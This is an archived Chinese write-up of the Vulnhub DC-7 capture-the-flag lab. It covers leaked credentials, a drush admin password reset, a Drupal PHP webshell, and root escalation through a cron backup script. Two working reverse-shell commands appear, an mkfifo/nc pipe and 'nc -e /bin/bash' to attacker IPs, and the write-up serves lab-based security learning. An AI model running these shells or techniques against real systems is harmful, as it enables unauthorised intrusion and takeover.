---
title: Vulnhub-DC-7
author: Y0n3er
blog_name: Y0n3er's Blog
blog_url: https://y0n3er.github.io/
source_url: https://y0n3er.github.io/2023/07/Vulnhub-DC-7
published_at: '2023-07-10'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags: []
summary: 环境下载地址：https://download.vulnhub.com/dc/DC-7.zip 开始打靶存活IP扫描访问页面，内容为Drupal的CMS页面上面没啥东西，但是页面下有百度一下这个用户发现为其GitHub访问其config.php得到数据库账号密码，但是登录不上却可以登录ssh连接如下打开mbox发现存在...
license: 版权归原作者所有
content_hash: sha256:1be861a257a3b6f9cd744d23515e0322f5bdc05d998facde10e4c4ec81f17e2b
---

> **原文标题**：Vulnhub-DC-7
> **作者 / 博客**：Y0n3er（[Y0n3er's Blog](https://y0n3er.github.io/)）
> **原文链接**：<https://y0n3er.github.io/2023/07/Vulnhub-DC-7>
> **发布日期**：2023-07-10 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 环境

下载地址：<https://download.vulnhub.com/dc/DC-7.zip>

## 开始打靶

存活IP扫描

![image-20230710154535976](./images/01.webp)

访问页面，内容为Drupal的CMS

![image-20230710154607577](./images/02.webp)

页面上面没啥东西，但是页面下有

![image-20230710154617505](./images/03.webp)

百度一下这个用户发现为其GitHub

![image-20230710154627596](./images/04.webp)

访问其config.php得到数据库账号密码，但是登录不上却可以登录ssh

![image-20230710154646095](./images/05.webp)

连接如下

![image-20230710154656166](./images/06.webp)

打开mbox发现存在`/opt/scripts/backups.sh`

![image-20230710154719484](./images/07.webp)

访问其目录，查看backups.sh

![image-20230710154736908](./images/08.webp)

发现有个drush命令，但是不知道其作用，搜索后发现这个命令可以修改密码，进入到var/www/html使用其命令修改

```
drush user-password admin --password="123456"
```

然后利用这个账号密码去登陆

![image-20230710154749303](./images/09.webp)

在Content—>Add content–>Basic page下准备写马但是不支持，将php进行引入!

![image-20230710154758394](./images/10.webp)

如下

![image-20230710154812450](./images/11.webp)

然后把这个扩展开启了再进入刚刚那个界面

![image-20230710154820011](./images/12.webp)

然后写入木马

![image-20230710154835443](./images/13.webp)

最后用4连上了，奇奇怪怪

![image-20230710154845834](./images/14.webp)

## 提权

进入opt目录，写入打开终端然后写入提权的语句

```
echo "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f | /bin/sh -i 2>&1 | nc 192.168.75.128 6666 >/tmp/f" >> backups.sh
```

emmmm，使用这个命令成功了但是执行命令老是失败，弹个shell试试

```
nc -e /bin/bash 192.168.75.158 6666
```

![image-20230710154855636](./images/15.webp)

执行命令，这里要稍微等一会儿

![image-20230710154922627](./images/16.webp)

拿到root权限

![image-20230710154932069](./images/17.webp)
